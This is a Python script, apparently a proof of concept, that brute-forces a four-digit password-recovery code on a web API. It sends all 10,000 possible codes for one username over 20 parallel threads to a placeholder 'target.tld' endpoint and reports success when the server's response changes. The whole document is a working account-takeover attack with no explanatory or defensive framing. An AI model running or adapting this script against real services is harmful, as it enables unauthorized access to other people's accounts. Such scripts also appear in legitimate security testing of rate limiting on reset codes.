import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

headers = {
    'Host': 'target.tld',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:139.0) Gecko/20100101 Firefox/139.0',
    'Accept': 'application/json, text/plain, */*',
    'Authorization': 'Bearer undefined',
}

def try_code(code):
    code_str = str(code).zfill(4)
    json_data = {
        'username': 'myuser',
        'code': code_str,
    }
    try:
        response = requests.post(
            'https://target.tld/api/v1/auth/recoverPass',
            headers=headers,
            json=json_data,
            timeout=9
        )
        if response.status_code != 422:
            print(f"[SUCCESS] Code: {code_str}")
            print(response.text)
            return True
    except requests.RequestException as e:
        print(f"[ERROR] Code: {code_str} - {e}")
    return False

def main():
    with ThreadPoolExecutor(max_workers=20) as executor:
        future_to_code = {executor.submit(try_code, code): code for code in range(10000)}
        for future in as_completed(future_to_code):
            if future.result():
                # Cancel all other futures if one is successful
                executor.shutdown(cancel_futures=True)
                break

if __name__ == '__main__':
    main()
